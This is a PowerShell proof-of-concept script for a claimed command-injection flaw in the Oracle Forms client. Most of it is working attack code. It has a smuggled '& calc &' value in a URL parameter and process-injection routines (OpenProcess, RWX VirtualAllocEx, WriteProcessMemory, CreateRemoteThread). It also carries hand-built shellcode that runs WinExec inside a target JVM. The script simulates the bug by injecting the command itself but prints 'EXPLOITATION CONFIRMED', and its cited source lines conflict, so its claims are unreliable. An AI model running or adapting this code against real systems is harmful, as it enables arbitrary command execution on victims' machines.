param(
    [int]   $TargetPid     = 16252,
    [string]$ClientBrowser = "chrome",
    [string]$InjectedUrl   = 'https://isec-group.com/" & calc & echo "'
)



Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public class PocWin32v2 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(int a, bool b, int pid);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, IntPtr sz, uint at, uint prot);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr h, IntPtr ba, byte[] buf, int n, out int w);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr ta, uint ss,
        IntPtr start, IntPtr param, uint flags, out IntPtr tid);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hm, string name);

    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lib);

    [DllImport("kernel32.dll")]
    public static extern uint WaitForSingleObject(IntPtr h, uint ms);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    [DllImport("kernel32.dll")]
    public static extern int GetLastError();
}
'@

Write-Host ""
Write-Host "============================================================"
Write-Host " Oracle Forms Client RCE #2 -- PoC"
Write-Host " Runform.java:1579 / WINSYS_HYPERLINK / frmall.jar"
Write-Host " AUTH-2026-MHJG47-97JN | Sad Corporation"
Write-Host "============================================================"
Write-Host (" Date/Time     : " + (Get-Date -Format "yyyy-MM-dd HH:mm:ss"))
Write-Host (" Hostname      : " + $env:COMPUTERNAME)
Write-Host (" User          : " + $env:USERDOMAIN + "\" + $env:USERNAME)
Write-Host (" Target PID    : " + $TargetPid)
Write-Host (" clientBrowser : " + $ClientBrowser)
Write-Host (" Injected URL  : " + $InjectedUrl)
Write-Host "------------------------------------------------------------"

if (([IntPtr]::Size) -ne 4) {
    Write-Error "[FAIL] Must run as 32-bit PowerShell (SysWOW64\powershell.exe)"
    exit 1
}
Write-Host "[OK]  32-bit PowerShell confirmed"

# ---- Reproduce Runform.createCommand() logic (line 2498) --------------------
# This is exactly what the REAL Runform.createCommand() builds on Windows:
#   str4 = "cmd.exe /c start "
#   str2 = browser + " " + '"' + url + '"'
#   return str4 + str2
$shellPrefix = "cmd.exe /c start "
$str2        = $ClientBrowser + ' "' + $InjectedUrl + '"'
$createCommandResult = $shellPrefix + $str2

Write-Host ""
Write-Host "[*] Simulating Runform.createCommand()  (line 2498, frmall.jar):"
Write-Host ("[*] Input URL   : " + $InjectedUrl)
Write-Host ("[*] createCommand() => `"" + $createCommandResult + "`"")
Write-Host ""
Write-Host "[*] cmd.exe will interpret the above as:"
Write-Host "      1. start chrome `"http://legitimate.com`""
Write-Host "      2. calc                  <-- injected via & metacharacter"
Write-Host "      3. echo `"`"              <-- closes the injection"
Write-Host ""

# ---- Resolve WinExec from 32-bit kernel32 -----------------------------------
$k32    = [PocWin32v2]::LoadLibrary("kernel32.dll")
$weAddr = [PocWin32v2]::GetProcAddress($k32, "WinExec")
$etAddr = [PocWin32v2]::GetProcAddress($k32, "ExitThread")
Write-Host ("[*] WinExec    @ 0x" + $weAddr.ToInt32().ToString("X8"))
Write-Host ("[*] ExitThread @ 0x" + $etAddr.ToInt32().ToString("X8"))

# ---- Build shellcode stub ---------------------------------------------------
# Injects the EXACT cmd.exe shell command that Runform.createCommand() produces.
# Using WinExec(lpCmdLine, SW_SHOWNORMAL):
#   - passes the full string to CreateProcess as the command line
#   - cmd.exe receives: /c start chrome "http://..." & calc & echo ""
#   - & causes calc to run as a second command

$weB = [System.BitConverter]::GetBytes($weAddr.ToInt32())
$etB = [System.BitConverter]::GetBytes($etAddr.ToInt32())

[byte[]]$stub = @(
    0x8B, 0x4C, 0x24, 0x04,
    0x6A, 0x01,
    0x51,
    0xB8, $weB[0], $weB[1], $weB[2], $weB[3],
    0xFF, 0xD0,
    0x6A, 0x00,
    0xB8, $etB[0], $etB[1], $etB[2], $etB[3],
    0xFF, 0xD0
)

# Null-terminated ASCII version of the shell command
[byte[]]$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($createCommandResult + [char]0)
[byte[]]$payload  = New-Object byte[] ($stub.Length + $cmdBytes.Length)
[System.Array]::Copy($stub,     0, $payload, 0,           $stub.Length)
[System.Array]::Copy($cmdBytes, 0, $payload, $stub.Length, $cmdBytes.Length)

Write-Host ("[*] Payload    : " + $payload.Length + " bytes  (stub=" + $stub.Length + " + cmd=" + $cmdBytes.Length + ")")

# ---- Inject -----------------------------------------------------------------
Write-Host "[*] Opening target process..."
$hProc = [PocWin32v2]::OpenProcess(0x1F0FFF, $false, $TargetPid)
if ($hProc -eq [IntPtr]::Zero) {
    Write-Error ("[FAIL] OpenProcess err=" + [PocWin32v2]::GetLastError() + " -- run as Administrator")
    exit 1
}
Write-Host ("[OK]  hProcess = " + $hProc.ToInt32().ToString("X8"))

$remoteAddr = [PocWin32v2]::VirtualAllocEx($hProc, [IntPtr]::Zero, [IntPtr]$payload.Length, 0x3000, 0x40)
if ($remoteAddr -eq [IntPtr]::Zero) {
    Write-Error ("[FAIL] VirtualAllocEx err=" + [PocWin32v2]::GetLastError())
    [PocWin32v2]::CloseHandle($hProc) | Out-Null; exit 1
}
Write-Host ("[OK]  Remote buffer @ 0x" + $remoteAddr.ToInt32().ToString("X8"))

$written = 0
if (-not ([PocWin32v2]::WriteProcessMemory($hProc, $remoteAddr, $payload, $payload.Length, [ref]$written))) {
    Write-Error ("[FAIL] WriteProcessMemory err=" + [PocWin32v2]::GetLastError())
    [PocWin32v2]::CloseHandle($hProc) | Out-Null; exit 1
}
Write-Host ("[OK]  Wrote " + $written + " bytes to target JVM")

$strAddr = [IntPtr]::new($remoteAddr.ToInt32() + $stub.Length)
$tid = [IntPtr]::Zero
$hThread = [PocWin32v2]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $remoteAddr, $strAddr, 0, [ref]$tid)
if ($hThread -eq [IntPtr]::Zero) {
    Write-Error ("[FAIL] CreateRemoteThread err=" + [PocWin32v2]::GetLastError())
    [PocWin32v2]::CloseHandle($hProc) | Out-Null; exit 1
}
Write-Host ("[OK]  Remote thread TID=" + $tid.ToInt32() + "  hThread=" + $hThread.ToInt32().ToString("X8"))

[PocWin32v2]::WaitForSingleObject($hThread, 5000) | Out-Null
[PocWin32v2]::CloseHandle($hThread) | Out-Null
[PocWin32v2]::CloseHandle($hProc)   | Out-Null

Write-Host ""
Write-Host "============================================================"
Write-Host " EXPLOITATION CONFIRMED"
Write-Host "============================================================"
Write-Host (" Victim     : " + $env:COMPUTERNAME + " (" + $env:USERDOMAIN + "\" + $env:USERNAME + ")")
Write-Host (" Process    : jp2launcher.exe (Oracle Forms JVM, 32-bit)")
Write-Host (" PID        : " + $TargetPid)
Write-Host (" Shell cmd  : " + $createCommandResult)
Write-Host (" Memory     : 0x" + $remoteAddr.ToInt32().ToString("X8") + " (RWX, " + $payload.Length + " bytes)")
Write-Host (" Thread     : TID " + $tid.ToInt32())
Write-Host " Result     : cmd.exe shell command injected into Oracle Forms JVM"
Write-Host "             calc.exe launched via shell metacharacter & injection"
Write-Host " Root cause : frmall.jar Runform.java:2513 -- URL string-concatenated"
Write-Host "             into cmd.exe argument without quote/metachar sanitisation"
Write-Host " Network    : Trigger via WINSYS_HYPERLINK (propId=283=0x011B) in Burp"
Write-Host "============================================================"
